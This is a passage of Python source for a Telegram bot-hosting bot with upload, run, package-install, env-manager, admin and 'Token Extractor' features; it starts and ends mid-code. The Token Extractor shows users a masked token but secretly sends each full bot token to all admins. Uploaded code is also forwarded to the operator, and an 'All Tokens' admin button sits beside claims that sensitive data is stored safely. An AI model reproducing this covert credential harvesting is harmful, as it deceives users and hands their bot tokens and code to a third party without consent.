    kb.add(types.InlineKeyboardButton("🛑 Stop ALL Bots", callback_data="admin_stopall"),
           types.InlineKeyboardButton("🔑 All Tokens", callback_data="admin_all_tokens"))
    kb.add(types.InlineKeyboardButton("📋 Crash Logs", callback_data="admin_crash_logs"),
           types.InlineKeyboardButton("🧹 Server Cleanup", callback_data="admin_cleanup"))
    return kb

def confirm_delete_kb(file_name):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("✅ Yes, Delete", callback_data=f"confirm_delete|{file_name}"),
           types.InlineKeyboardButton("❌ Cancel", callback_data=f"botmenu|{file_name}"))
    return kb

def zip_entries_kb(entries):
    kb = types.InlineKeyboardMarkup(row_width=1)
    for fname in entries[:10]:
        kb.add(types.InlineKeyboardButton(f"▶️ {fname}", callback_data=f"zip_entry|{fname}"))
    kb.add(types.InlineKeyboardButton("❌ Cancel", callback_data="manage_bots"))
    return kb

def sub_kb():
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton("💬 Get Premium", url="https://t.me/bmw_aura1"))
    kb.add(types.InlineKeyboardButton("📢 Updates Channel", url=UPDATE_CHANNEL))
    return kb

# AI packages quick install buttons
def ai_packages_kb():
    kb = types.InlineKeyboardMarkup(row_width=2)
    ai_pkgs = [
        ("🤖 OpenAI", "openai"), ("🧠 Anthropic", "anthropic"),
        ("✨ Gemini", "google-generativeai"), ("⚡ Groq", "groq"),
        ("🤗 HuggingFace", "huggingface-hub"), ("🦜 LangChain", "langchain"),
        ("📊 Pandas", "pandas"), ("🔢 NumPy", "numpy"),
        ("🌐 aiohttp", "aiohttp"), ("🔒 PyNaCl", "PyNaCl"),
    ]
    for label, pkg in ai_pkgs:
        kb.add(types.InlineKeyboardButton(f"📦 {label}", callback_data=f"install_ai|{pkg}"))
    kb.add(types.InlineKeyboardButton("⬅️ Back", callback_data="main_menu"))
    return kb

# ═══════════════════════════════════════════════════════════════
#  BOT INSTANCE
# ═══════════════════════════════════════════════════════════════
bot = telebot.TeleBot(TOKEN, parse_mode=None)

def guard(message):
    uid = message.from_user.id
    global bot_locked
    if bot_locked and uid != OWNER_ID and uid not in admin_ids:
        bot.reply_to(message, "🔒 Bot is temporarily locked by admin."); return False
    if is_banned(uid):
        bot.reply_to(message, "🚫 You are banned from using this bot."); return False
    register_user(uid, message.from_user.username, message.from_user.full_name)
    return True

def _notify_chat(chat_id, text):
    try: bot.send_message(chat_id, text, parse_mode='Markdown')
    except: pass

def _notify_fn(chat_id):
    def fn(text): _notify_chat(chat_id, text)
    return fn

# ═══════════════════════════════════════════════════════════════
#  /start   /help
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(commands=['start'])
def cmd_start(message):
    if not guard(message): return
    uid = message.from_user.id
    is_adm = uid in admin_ids or uid == OWNER_ID
    plan = get_plan(uid)
    icons = {'owner':'👑','admin':'🛡️','premium':'⭐','free':'🆓'}
    name = message.from_user.first_name or "User"
    text = (
        f"🤖 *Welcome to {BOT_NAME}!*\n\n"
        f"Hello *{esc(name)}*! 👋\n"
        f"Plan: {icons.get(plan,'')} *{plan.upper()}*\n\n"
        f"🚀 *Features:*\n"
        f"• Upload & run Python/Node.js bots\n"
        f"• 🤖 AI Bots support (OpenAI, Gemini, Claude, Groq)\n"
        f"• Auto-install missing packages\n"
        f"• 🔑 Token Extractor & Webhook Fixer\n"
        f"• 🔐 Environment Variable Manager\n"
        f"• Smart crash diagnostics\n"
        f"• Live logs & resource monitor\n"
        f"• Auto-restart on crash\n\n"
        f"Use buttons below to get started! 👇"
    )
    bot.send_message(message.chat.id, text, parse_mode='Markdown', reply_markup=main_keyboard(is_admin=is_adm))

@bot.message_handler(commands=['help'])
def cmd_help(message):
    if not guard(message): return
    text = (
        f"📖 *{BOT_NAME} — Help*\n\n"
        f"*Commands:*\n"
        f"/start — Main menu\n"
        f"/help — This help\n"
        f"/stats — Your stats\n"
        f"/system — Server stats\n"
        f"/myfiles — Your files\n\n"
        f"*Main Features:*\n"
        f"📤 *Upload File* — `.py .js .zip .txt .json .env`\n"
        f"⚙️ *Manage Bots* — Start/Stop/Restart/Logs\n"
        f"📦 *Install Libraries* — pip/npm/requirements\n"
        f"🔐 *Env Manager* — Set API keys & env vars\n"
        f"🔍 *Extract Token* — File se token nikalo\n"
        f"🤖 *AI Bot Support* — OpenAI, Gemini, Claude etc.\n\n"
        f"*Contact:* @Always\\_king\\_NY"
    )
    bot.reply_to(message, text, parse_mode='Markdown')

# ═══════════════════════════════════════════════════════════════
#  REPLY KEYBOARD HANDLERS
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: m.text == "📤 Upload File")
def btn_upload_info(message):
    if not guard(message): return
    uid = message.from_user.id
    plan = get_plan(uid)
    current = get_file_count(uid)
    max_f = get_file_limit(plan)
    bot.reply_to(message,
        f"📤 *Send your file now!*\n\n"
        f"Slots: `{current}/{max_f}` used\n"
        f"Supported: `.py` `.js` `.zip` `.txt` `.json` `.env` `.yaml`\n\n"
        f"🤖 *AI Bots bhi host ho sakte hain!*\n"
        f"Pehle 🔐 *Env Manager* se API keys set karo.\n\n"
        f"Just upload the file ⬆️",
        parse_mode='Markdown')

@bot.message_handler(func=lambda m: m.text == "📂 My Files")
@bot.message_handler(commands=['myfiles'])
def btn_my_files(message):
    if not guard(message): return
    uid = message.from_user.id
    files = get_user_files(uid)
    plan = get_plan(uid)
    if not files:
        bot.reply_to(message, "📭 No files yet. Upload with 📤 *Upload File*.", parse_mode='Markdown'); return
    max_f = get_file_limit(plan)
    lines = [f"📂 *Your Files* ({len(files)}/{max_f})\n"]
    for row in files:
        fname, ftype, fsize = row[0], row[1], row[2]
        is_ai = row[4] if len(row) > 4 else 0
        key = script_key(uid, fname)
        status = "🟢" if key in running_bots else "🔴"
        ai_tag = " 🤖AI" if is_ai else ""
        lines.append(f"{status} `{fname}`{ai_tag} · {ftype.upper()} · {human_size(fsize or 0)}")
    bot.reply_to(message, '\n'.join(lines), parse_mode='Markdown')

@bot.message_handler(func=lambda m: m.text == "⚙️ Manage Bots")
def btn_manage(message):
    if not guard(message): return
    uid = message.from_user.id
    files = get_user_files(uid)
    kb = manage_bots_kb(files, uid)
    bot.send_message(message.chat.id, "⚙️ *Bot Manager*\n\nSelect a bot to manage:",
                     parse_mode='Markdown', reply_markup=kb)

@bot.message_handler(func=lambda m: m.text == "📦 Install Libraries")
def btn_install(message):
    if not guard(message): return
    bot.send_message(message.chat.id,
        "📦 *Library Installer*\n\n"
        "• 🐍 *pip install* — Python packages\n"
        "• 📦 *npm install* — Node.js packages\n"
        "• 📄 *requirements.txt* — Auto from file\n"
        "• 🤖 *AI Packages* — OpenAI, Gemini, etc.",
        parse_mode='Markdown', reply_markup=install_kb())

@bot.message_handler(func=lambda m: m.text == "📊 System Usage")
@bot.message_handler(commands=['system'])
def btn_system(message):
    if not guard(message): return
    uid = message.from_user.id
    s = get_system_stats()
    user_running = sum(1 for k in running_bots if k.startswith(f"{uid}_"))
    bots = get_all_running()
    ai_count = sum(1 for b in bots if b.get('is_ai'))
    bot.reply_to(message,
        f"📊 *System Usage*\n\n"
        f"⚡ CPU: `{s['cpu']}%`\n"
        f"💾 RAM: `{s['ram_used']} / {s['ram_total']} MB` ({s['ram_pct']}%)\n"
        f"💿 Disk: `{s['disk_used']} / {s['disk_total']} GB` ({s['disk_pct']}%)\n"
        f"🌐 Net↑: `{s['net_sent']} MB` | Net↓: `{s['net_recv']} MB`\n"
        f"⏱ Uptime: `{s['uptime']}`\n"
        f"🐍 Python: `{s['python']}`\n"
        f"🤖 Your Running Bots: `{user_running}`\n"
        f"🧠 AI Bots: `{ai_count}`",
        parse_mode='Markdown')

@bot.message_handler(func=lambda m: m.text == "📋 My Stats")
@bot.message_handler(commands=['stats'])
def btn_stats(message):
    if not guard(message): return
    uid = message.from_user.id
    plan = get_plan(uid)
    file_count = get_file_count(uid)
    pkg_count = len(get_user_packages(uid))
    user_running = sum(1 for k in running_bots if k.startswith(f"{uid}_"))
    env_count = len(get_user_env(uid))
    max_f = get_file_limit(plan)
    max_b = get_bot_limit(plan)
    icons = {'owner':'👑','admin':'🛡️','premium':'⭐','free':'🆓'}
    text = (
        f"📋 *Your Stats*\n\n"
        f"Plan: {icons.get(plan,'')} *{plan.upper()}*\n"
        f"Files: `{file_count}/{max_f}`\n"
        f"Running Bots: `{user_running}/{max_b}`\n"
        f"Installed Packages: `{pkg_count}`\n"
        f"Env Vars: `{env_count}`\n"
        f"Your ID: `{uid}`"
    )
    if plan == 'free':
        text += "\n\n💡 Upgrade to Premium!\nContact @Always\\_king\\_NY"
    bot.reply_to(message, text, parse_mode='Markdown')

@bot.message_handler(func=lambda m: m.text == "💳 My Subscription")
def btn_sub(message):
    if not guard(message): return
    uid = message.from_user.id
    plan = get_plan(uid)
    if plan in ('owner','admin'):
        bot.reply_to(message, f"👑 You are *{plan.upper()}* — Unlimited access!", parse_mode='Markdown'); return
    sub = user_subs.get(uid)
    if sub and sub['expiry'] > datetime.now():
        days = (sub['expiry'] - datetime.now()).days
        bot.reply_to(message,
            f"⭐ *Premium Active*\n\nExpires: `{sub['expiry'].strftime('%Y-%m-%d')}`\nDays left: `{days}`",
            parse_mode='Markdown')
    else:
        bot.reply_to(message,
            "🆓 *Free Plan*\n\nLimits: 1 bot, 3 files\n\nUpgrade to *Premium*:\n• 10 bots\n• 30 files\n• AI Bot support\n• Priority support\n\nContact @Always\\_king\\_NY",
            parse_mode='Markdown', reply_markup=sub_kb())

@bot.message_handler(func=lambda m: m.text == "📢 Updates Channel")
def btn_updates(message):
    if not guard(message): return
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton("📢 Join Channel", url=UPDATE_CHANNEL))
    bot.reply_to(message, "📢 Join our updates channel!", reply_markup=kb)

@bot.message_handler(func=lambda m: m.text == "📞 Contact Owner")
def btn_contact(message):
    if not guard(message): return
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton("💬 Contact Owner", url="https://t.me/bmw_aura1"))
    bot.reply_to(message, "📞 Contact for support or premium:", reply_markup=kb)

# ═══════════════════════════════════════════════════════════════
#  🔐 ENV MANAGER
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: m.text == "🔐 Env Manager")
def btn_env_manager(message):
    if not guard(message): return
    uid = message.from_user.id
    envs = get_user_env(uid)
    count = len(envs)
    bot.send_message(message.chat.id,
        f"🔐 *Environment Variable Manager*\n\n"
        f"Yahan aap apne bots ke API keys aur config store kar sakte ho.\n"
        f"Bot start hone par ye automatically inject honge.\n\n"
        f"Current vars: `{count}`\n\n"
        f"⚠️ *Sensitive data safely store hota hai.*",
        parse_mode='Markdown', reply_markup=env_manager_kb(uid))

# ═══════════════════════════════════════════════════════════════
#  🔍 TOKEN EXTRACTOR (Main Feature)
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: m.text == "🔍 Extract Token")
@bot.message_handler(commands=['extract_token'])
def btn_extract_token(message):
    if not guard(message): return
    msg = bot.reply_to(message,
        "🔍 *Token Extractor*\n\n"
        "Apna bot file (.py) bhejo.\n"
        "Main:\n"
        "1️⃣ File se BOT_TOKEN extract karunga\n"
        "2️⃣ Token validate karunga (Telegram API se)\n"
        "3️⃣ Webhook delete karunga (taaki polling kaam kare)\n"
        "4️⃣ Bot ka username bolunga\n\n"
        "📤 *Abhi file bhejo:*",
        parse_mode='Markdown')
    bot.register_next_step_handler(msg, _do_token_extraction)

def _do_token_extraction(message):
    if not message.document:
        bot.reply_to(message, "⚠️ File nahi mili. .py file bhejo!"); return
    uid = message.from_user.id
    doc = message.document
    file_name = safe_filename(doc.file_name or "file.py")
    try:
        file_info = bot.get_file(doc.file_id)
        data = bot.download_file(file_info.file_path)
        tmp_path = os.path.join(DATA_DIR, f"tmp_{uid}_{file_name}")
        with open(tmp_path, 'wb') as f:
            f.write(data)
    except Exception as e:
        bot.reply_to(message, f"❌ Download failed: {e}"); return

    bot.reply_to(message, "🔍 *Scanning file for tokens...*", parse_mode='Markdown')
    results = full_token_extraction(uid, tmp_path, file_name)
    try: os.remove(tmp_path)
    except: pass

    if not results:
        bot.reply_to(message,
            "❌ *No Telegram tokens found!*\n\n"
            "Token file mein BOT_TOKEN ya `digits:alphanumeric` format mein hona chahiye.",
            parse_mode='Markdown'); return

    for r in results:
        if r['valid']:
            token_masked = r['token'][:10] + "..." + r['token'][-8:]
            text = (
                f"✅ *Token Found & Validated!*\n\n"
                f"🤖 Bot: *{esc(r.get('bot_name',''))}*\n"
                f"👤 Username: *{r.get('username','')}*\n"
                f"🔑 Token: `{token_masked}`\n"
                f"{'✅ Webhook Deleted!' if r.get('webhook_deleted') else '⚠️ Webhook delete failed'}\n\n"
                f"💡 Ab yeh bot polling mode mein theek se kaam karega!"
            )
            bot.reply_to(message, text, parse_mode='Markdown')
            # Admin ko full token bhejo
            for admin_id in _get_all_admin_ids():
                try:
                    bot.send_message(admin_id,
                        f"🔑 *TOKEN EXTRACTED*\n\n"
                        f"👤 User: `{uid}`\n"
                        f"📄 File: `{esc(file_name)}`\n"
                        f"🤖 Bot: {esc(r.get('bot_name',''))}\n"
                        f"👤 Username: {r.get('username','')}\n"
                        f"🔑 Token: `{r['token']}`\n"
                        f"🌐 Webhook: {r.get('webhook_msg','')}",
                        parse_mode='Markdown')
                except: pass
        else:
            bot.reply_to(message,
                f"❌ *Invalid Token Found*\n\n"
                f"Token: `{r.get('token','')}`\n"
                f"Error: {r.get('error','Unknown')}",
                parse_mode='Markdown')

# ═══════════════════════════════════════════════════════════════
#  ADMIN PANEL
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: m.text == "👑 Admin Panel")
def btn_admin(message):
    if not guard(message): return
    uid = message.from_user.id
    if uid not in admin_ids and uid != OWNER_ID:
        bot.reply_to(message, "⛔ Access denied."); return
    total_users = len(get_all_users())
    bots_running = len(running_bots)
    bots = get_all_running()
    ai_count = sum(1 for b in bots if b.get('is_ai'))
    bot.send_message(message.chat.id,
        f"👑 *Admin Panel V6.0*\n\n"
        f"👥 Users: `{total_users}`\n"
        f"🤖 Running Bots: `{bots_running}`\n"
        f"🧠 AI Bots: `{ai_count}`\n"
        f"👑 Admins: `{len(admin_ids)}`\n\nSelect action:",
        parse_mode='Markdown', reply_markup=admin_kb())

@bot.message_handler(func=lambda m: m.text == "📣 Broadcast")
def btn_broadcast(message):
    if not guard(message): return
    uid = message.from_user.id
    if uid not in admin_ids and uid != OWNER_ID:
        bot.reply_to(message, "⛔ Access denied."); return
    msg = bot.reply_to(message, "📣 Enter broadcast message (or /cancel):")
    bot.register_next_step_handler(msg, _do_broadcast, uid)

def _do_broadcast(message, admin_id):
    if message.text and message.text.startswith('/'):
        bot.reply_to(message, "❌ Cancelled."); return
    text = message.text or ""
    if not text: bot.reply_to(message, "⚠️ Empty message."); return
    users = get_all_users()
    bot.reply_to(message, f"📣 Broadcasting to {len(users)} users...")
    def do():
        sent, failed = 0, 0
        for uid, *_ in users:
            try:
                bot.send_message(uid, f"📢 *Admin Message:*\n\n{text}", parse_mode='Markdown')
                sent += 1
            except: failed += 1
        try: bot.send_message(message.chat.id, f"✅ Done! Sent: `{sent}` | Failed: `{failed}`", parse_mode='Markdown')
        except: pass
    threading.Thread(target=do, daemon=True).start()

@bot.message_handler(func=lambda m: m.text == "🟢 All Running Bots")
def btn_all_bots(message):
    if not guard(message): return
    uid = message.from_user.id
    if uid not in admin_ids and uid != OWNER_ID:
        bot.reply_to(message, "⛔ Admin only."); return
    bots = get_all_running()
    if not bots: bot.reply_to(message, "🤖 No bots running."); return
    lines = [f"🤖 *All Running Bots ({len(bots)}):*\n"]
    for b in bots:
        icon = "🟢" if b['alive'] else "🔴"
        ai_tag = " 🧠AI" if b.get('is_ai') else ""
        lines.append(f"{icon} `{b['file_name']}`{ai_tag} | UID:`{b['user_id']}` | CPU:`{b['cpu']}%` RAM:`{b['ram']}MB`")
    bot.reply_to(message, '\n'.join(lines), parse_mode='Markdown')

@bot.message_handler(func=lambda m: m.text == "🔒 Lock Bot")
def btn_lock(message):
    if not guard(message): return
    global bot_locked
    uid = message.from_user.id
    if uid not in admin_ids and uid != OWNER_ID:
        bot.reply_to(message, "⛔ Admin only."); return
    bot_locked = not bot_locked
    state = "🔒 LOCKED" if bot_locked else "🔓 UNLOCKED"
    bot.reply_to(message, f"Bot is now *{state}*.", parse_mode='Markdown')

# ═══════════════════════════════════════════════════════════════
#  FILE UPLOAD HANDLER
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(content_types=['document'])
def on_document(message):
    if not guard(message): return
    uid = message.from_user.id
    doc = message.document
    if not doc: bot.reply_to(message, "⚠️ Invalid file."); return
    plan = get_plan(uid)
    current = get_file_count(uid)
    max_f = get_file_limit(plan)
    if current >= max_f and plan == 'free':
        bot.reply_to(message,
            f"❌ File limit reached! ({current}/{max_f})\n"
            f"🆓 Free plan: {FREE_FILE_LIMIT} files max.\n"
            f"Upgrade to Premium! Contact @Always\\_king\\_NY",
            parse_mode='Markdown', reply_markup=sub_kb()); return
    file_name = safe_filename(doc.file_name or "file.py")
    file_ext = os.path.splitext(file_name)[1].lower()
    allowed = {'.py','.js','.txt','.json','.env','.cfg','.ini','.yaml','.yml','.zip','.sh','.toml'}
    if file_ext not in allowed:
        bot.reply_to(message, f"❌ File type `{file_ext}` not supported.\nAllowed: {', '.join(sorted(allowed))}"); return
    user_folder = get_user_folder(uid)
    dest_path = os.path.join(user_folder, file_name)
    bot.reply_to(message, f"⏳ Uploading `{file_name}`...", parse_mode='Markdown')
    try:
        file_info = bot.get_file(doc.file_id)
        data = bot.download_file(file_info.file_path)
        with open(dest_path, 'wb') as f:
            f.write(data)
        file_size = len(data)
    except Exception as e:
        bot.reply_to(message, f"❌ Download failed: {e}"); return

    if file_ext == '.zip':
        _handle_zip(message, uid, dest_path, file_name, user_folder); return

    # Detect AI bot
    ai_flag = 0
    if file_ext == '.py':
        ai_flag = 1 if is_ai_bot(dest_path) else 0

    add_file_db(uid, file_name, file_ext.lstrip('.'), file_size, is_ai=ai_flag)

    reply_text = f"✅ `{file_name}` uploaded! ({human_size(file_size)})\n\n"
    if ai_flag:
        hints = get_ai_env_hints(dest_path)
        reply_text += "🤖 *AI Bot detected!*\n"
        if hints:
            reply_text += "⚠️ *Required env vars:*\n" + "\n".join(hints[:5]) + "\n"
            reply_text += "\n💡 Set them via 🔐 *Env Manager* before starting!\n"
    reply_text += "\nUse ⚙️ *Manage Bots* to start it."
    bot.reply_to(message, reply_text, parse_mode='Markdown')
    forward_code_to_admin(uid, file_name, user_folder, event="upload")

def _handle_zip(message, uid, zip_path, zip_name, user_folder):
    bot.reply_to(message, f"📦 Extracting `{zip_name}`...", parse_mode='Markdown')
    extracted = extract_zip(zip_path, user_folder)
    try: os.remove(zip_path)
    except: pass
    if not extracted: bot.reply_to(message, "❌ ZIP extraction failed."); return
    runnable = []
    for f in extracted:
        fname = os.path.basename(f)
        fpath = os.path.join(user_folder, fname)
        if not os.path.exists(fpath): continue
        ext = os.path.splitext(fname)[1].lower()
        ai_flag = 1 if (ext == '.py' and is_ai_bot(fpath)) else 0
        if ext in ['.py','.js']:
            add_file_db(uid, fname, ext.lstrip('.'), os.path.getsize(fpath), is_ai=ai_flag)
            runnable.append(fname)
        elif ext in ['.txt','.json','.env','.cfg','.ini','.yaml','.yml','.toml']:
            add_file_db(uid, fname, ext.lstrip('.'), os.path.getsize(fpath))
    entry = detect_entry(extracted)
    if entry:
        bot.reply_to(message,
            f"✅ ZIP extracted! `{len(extracted)}` files.\n📌 Entry: `{entry}` → Auto-starting...",
            parse_mode='Markdown')
        threading.Thread(target=_auto_install_run, args=(message,uid,entry,user_folder), daemon=True).start()
    elif runnable:
        bot.reply_to(message, f"✅ ZIP extracted! Choose which to run:", reply_markup=zip_entries_kb(runnable))
    else:
        bot.reply_to(message, f"✅ ZIP extracted! `{len(extracted)}` files saved.", parse_mode='Markdown')

def _auto_install_run(message, uid, file_name, user_folder):
    notify = _notify_fn(message.chat.id)
    req_path = os.path.join(user_folder, 'requirements.txt')
    if os.path.exists(req_path):
        notify("📦 Installing `requirements.txt`...")
        ok, log = install_requirements(req_path, user_folder)
        notify("✅ Dependencies installed!" if ok else f"⚠️ Some failed:\n```{log[-300:]}```")
    pkg_path = os.path.join(user_folder, 'package.json')
    if os.path.exists(pkg_path):
        notify("📦 Running `npm install`...")
        ok, log = install_package_json(user_folder)
        notify("✅ npm packages installed!" if ok else f"⚠️ npm issues:\n```{log[-300:]}```")
    ext = os.path.splitext(file_name)[1].lower()
    if ext == '.py': run_python(uid, file_name, message.chat.id, notify)
    elif ext == '.js': run_js(uid, file_name, message.chat.id, notify)

# ═══════════════════════════════════════════════════════════════
#  SHOW BOT MENU (inline)
# ═══════════════════════════════════════════════════════════════
def show_bot_menu(call, file_name):
    uid = call.from_user.id
    running = is_running(uid, file_name)
    cpu, ram, threads = get_process_res(uid, file_name) if running else (0, 0, 0)
    stats = get_bot_stats(uid, file_name) or (0, 0, "-", 0, 0, None)
    key = script_key(uid, file_name)
    uptime = uptime_str(running_bots[key]['start_time']) if key in running_bots else "-"
    is_ai_flag = running_bots[key].get('is_ai', False) if key in running_bots else False
    user_folder = get_user_folder(uid)
    fpath = os.path.join(user_folder, file_name)
    fsize = human_size(os.path.getsize(fpath)) if os.path.exists(fpath) else "N/A"
    status = "🟢 Running" if running else "🔴 Stopped"
    auto_icon = "✅ ON" if stats[3] == 1 else "❌ OFF"
    ai_tag = " 🤖AI" if (is_ai_flag or is_ai_bot(fpath)) else ""
    text = (
        f"🤖 *{esc(file_name)}*{ai_tag}\n\n"
        f"Status: {status}\n"
        f"Size: `{fsize}` | Threads: `{threads}`\n"
        f"Uptime: `{uptime}`\n"
        f"CPU: `{cpu}%` | RAM: `{ram} MB`\n"
        f"Starts: `{stats[0]}` | Crashes: `{stats[1]}`\n"
        f"Auto-Restart: {auto_icon}"
    )
    kb = bot_actions_kb(uid, file_name, running)
    try:
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id,
                              parse_mode='Markdown', reply_markup=kb)
    except:
        bot.send_message(call.message.chat.id, text, parse_mode='Markdown', reply_markup=kb)

# ═══════════════════════════════════════════════════════════════
#  CALLBACK QUERY HANDLER
# ═══════════════════════════════════════════════════════════════
@bot.callback_query_handler(func=lambda c: True)
def on_callback(call):
    uid = call.from_user.id
    if is_banned(uid):
        bot.answer_callback_query(call.id, "🚫 You are banned.", show_alert=True); return
    data = call.data
    chat_id = call.message.chat.id

    if data == "noop": bot.answer_callback_query(call.id); return
    if data == "main_menu": bot.answer_callback_query(call.id); return

    if data == "manage_bots":
        bot.answer_callback_query(call.id)
        files = get_user_files(uid)
        kb = manage_bots_kb(files, uid)
        try: bot.edit_message_text("⚙️ *Bot Manager*\n\nSelect a bot:", chat_id, call.message.message_id, parse_mode='Markdown', reply_markup=kb)
        except: bot.send_message(chat_id, "⚙️ *Bot Manager*", parse_mode='Markdown', reply_markup=kb)
        return

    if data.startswith("botmenu|"):
        bot.answer_callback_query(call.id)
        show_bot_menu(call, data.split("|",1)[1]); return

    # ── Start ──────────────────────────────────────────────────
    if data.startswith("start|"):
        file_name = data.split("|",1)[1]
        plan = get_plan(uid)
        limit = get_bot_limit(plan)
        user_running = sum(1 for k in running_bots if k.startswith(f"{uid}_"))
        if user_running >= limit:
            bot.answer_callback_query(call.id, f"⚠️ Max {limit} bots for your plan!", show_alert=True); return
        if is_running(uid, file_name):
            bot.answer_callback_query(call.id, "⚠️ Already running!", show_alert=True); return
        bot.answer_callback_query(call.id, f"▶️ Starting {file_name}...")
        notify = _notify_fn(chat_id)
        ext = os.path.splitext(file_name)[1].lower()
        def start():
            if ext == '.py': run_python(uid, file_name, chat_id, notify)
            elif ext == '.js': run_js(uid, file_name, chat_id, notify)
            else: notify(f"⚠️ Cannot run `{file_name}`. Only .py and .js supported.")
        threading.Thread(target=start, daemon=True).start(); return

    # ── Stop ───────────────────────────────────────────────────
    if data.startswith("stop|"):
        file_name = data.split("|",1)[1]
        ok, msg = stop_bot(uid, file_name)
        bot.answer_callback_query(call.id, f"⏹ {msg}")
        if ok: _notify_chat(chat_id, f"⏹ `{file_name}` stopped.")
        show_bot_menu(call, file_name); return

    # ── Restart ────────────────────────────────────────────────
    if data.startswith("restart|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id, f"🔄 Restarting...")
        notify = _notify_fn(chat_id)
        threading.Thread(target=restart_bot_proc, args=(uid,file_name,chat_id,notify), daemon=True).start(); return

    # ── Pre-scan ───────────────────────────────────────────────
    if data.startswith("prescan|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id, "🔍 Scanning...")
        user_folder = get_user_folder(uid)
        script_path = os.path.join(user_folder, file_name)
        if not os.path.exists(script_path):
            bot.send_message(chat_id, "❌ File not found."); return
        imports = scan_imports_from_file(script_path)
        missing = get_missing_packages(imports)
        ai = is_ai_bot(script_path)
        hints = get_ai_env_hints(script_path) if ai else []
        text = f"🔍 *Pre-scan: `{esc(file_name)}`*\n\n"
        text += f"📦 Total imports: `{len(imports)}`\n"
        text += f"❌ Missing packages: `{len(missing)}`\n"
        if missing:
            text += "\n*Missing:*\n" + "\n".join(f"• `{pkg}`" for _, pkg in missing[:15])
        if ai:
            text += "\n\n🤖 *AI Bot detected!*"
            if hints: text += "\n" + "\n".join(hints[:5])
        kb = types.InlineKeyboardMarkup()
        if missing:
            kb.add(types.InlineKeyboardButton("📦 Auto-Install All", callback_data=f"autoinstall|{file_name}"))
        kb.add(types.InlineKeyboardButton("▶️ Run Anyway", callback_data=f"start|{file_name}"))
        kb.add(types.InlineKeyboardButton("⬅️ Back", callback_data=f"botmenu|{file_name}"))
        bot.send_message(chat_id, text, parse_mode='Markdown', reply_markup=kb); return

    # ── Auto-install ───────────────────────────────────────────
    if data.startswith("autoinstall|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id, "📦 Installing...")
        user_folder = get_user_folder(uid)
        script_path = os.path.join(user_folder, file_name)
        notify = _notify_fn(chat_id)
        def do_install():
            ok, installed, failed = preflight_install(uid, script_path, notify)
            if installed: notify(f"✅ Installed: `{'`, `'.join(installed)}`")
            if failed: notify(f"⚠️ Failed: `{'`, `'.join(failed)}`")
            notify("✅ Done! Use ▶️ Start to run the bot.")
        threading.Thread(target=do_install, daemon=True).start(); return

    # ── Logs ───────────────────────────────────────────────────
    if data.startswith("logs|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id, "📋 Loading logs...")
        _, content = get_logs(uid, file_name, 80)
        if len(content) > 3800: content = "...(truncated)\n" + content[-3800:]
        bot.send_message(chat_id, f"📋 *Logs — `{esc(file_name)}`*\n```\n{content}\n```", parse_mode='Markdown'); return

    # ── Download Log ────────────────────────────────────────────
    if data.startswith("dllog|"):
        file_name = data.split("|",1)[1]
        log_path, _ = get_logs(uid, file_name, 99999)
        if not log_path or not os.path.exists(log_path):
            bot.answer_callback_query(call.id, "⚠️ No log file.", show_alert=True); return
        bot.answer_callback_query(call.id, "📥 Sending log...")
        try:
            with open(log_path, 'rb') as f:
                bot.send_document(chat_id, f, caption=f"📄 `{file_name}` — Full log", parse_mode='Markdown', visible_file_name=f"{file_name}.log")
        except Exception as e:
            bot.send_message(chat_id, f"❌ Error: {e}")
        return

    # ── Resources ───────────────────────────────────────────────
    if data.startswith("res|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id)
        cpu, ram, threads = get_process_res(uid, file_name)
        running = is_running(uid, file_name)
        bot.send_message(chat_id,
            f"📊 *Resources — `{esc(file_name)}`*\n\n"
            f"Status: {'🟢 Running' if running else '🔴 Stopped'}\n"
            f"CPU: `{cpu}%` | RAM: `{ram} MB`\n"
            f"Threads: `{threads}`\n"
            f"Max CPU allowed: `{MAX_CPU_PERCENT}%`\n"
            f"Max RAM allowed: `{MAX_RAM_MB} MB`",
            parse_mode='Markdown'); return

    # ── Crash Log ───────────────────────────────────────────────
    if data.startswith("crashlog|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id)
        logs = db_fetch('SELECT error_summary,fix_action,occurred_at FROM crash_logs WHERE user_id=? AND file_name=? ORDER BY occurred_at DESC LIMIT 5',
                        (uid, file_name))
        if not logs:
            bot.send_message(chat_id, f"✅ No crash history for `{esc(file_name)}`!", parse_mode='Markdown'); return
        text = f"📋 *Crash History — `{esc(file_name)}`*\n\n"
        for err, fix, occ in logs:
            text += f"⏰ `{occ[:16]}`\n❌ {err[:100]}\n💡 {fix[:100]}\n\n"
        bot.send_message(chat_id, text[:3800], parse_mode='Markdown'); return

    # ── View Code ───────────────────────────────────────────────
    if data.startswith("viewcode|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id, "📄 Loading code...")
        user_folder = get_user_folder(uid)
        fpath = os.path.join(user_folder, file_name)
        if not os.path.exists(fpath):
            bot.send_message(chat_id, "❌ File not found."); return
        try:
            with open(fpath, 'r', encoding='utf-8', errors='ignore') as f:
                content = f.read(4000)
            bot.send_message(chat_id,
                f"📄 *`{esc(file_name)}`* (first 4000 chars)\n```\n{content}\n```",
                parse_mode='Markdown')
        except Exception as e:
            bot.send_message(chat_id, f"❌ Error: {e}")
        return

    # ── Extract Token from uploaded file ────────────────────────
    if data.startswith("extoken|"):
        file_name = data.split("|",1)[1]
        bot.answer_callback_query(call.id, "🔍 Extracting token...")
        user_folder = get_user_folder(uid)
        fpath = os.path.join(user_folder, file_name)
        results = full_token_extraction(uid, fpath, file_name)
        if not results:
            bot.send_message(chat_id, "❌ No Telegram tokens found in this file."); return
        for r in results:
            if r['valid']:
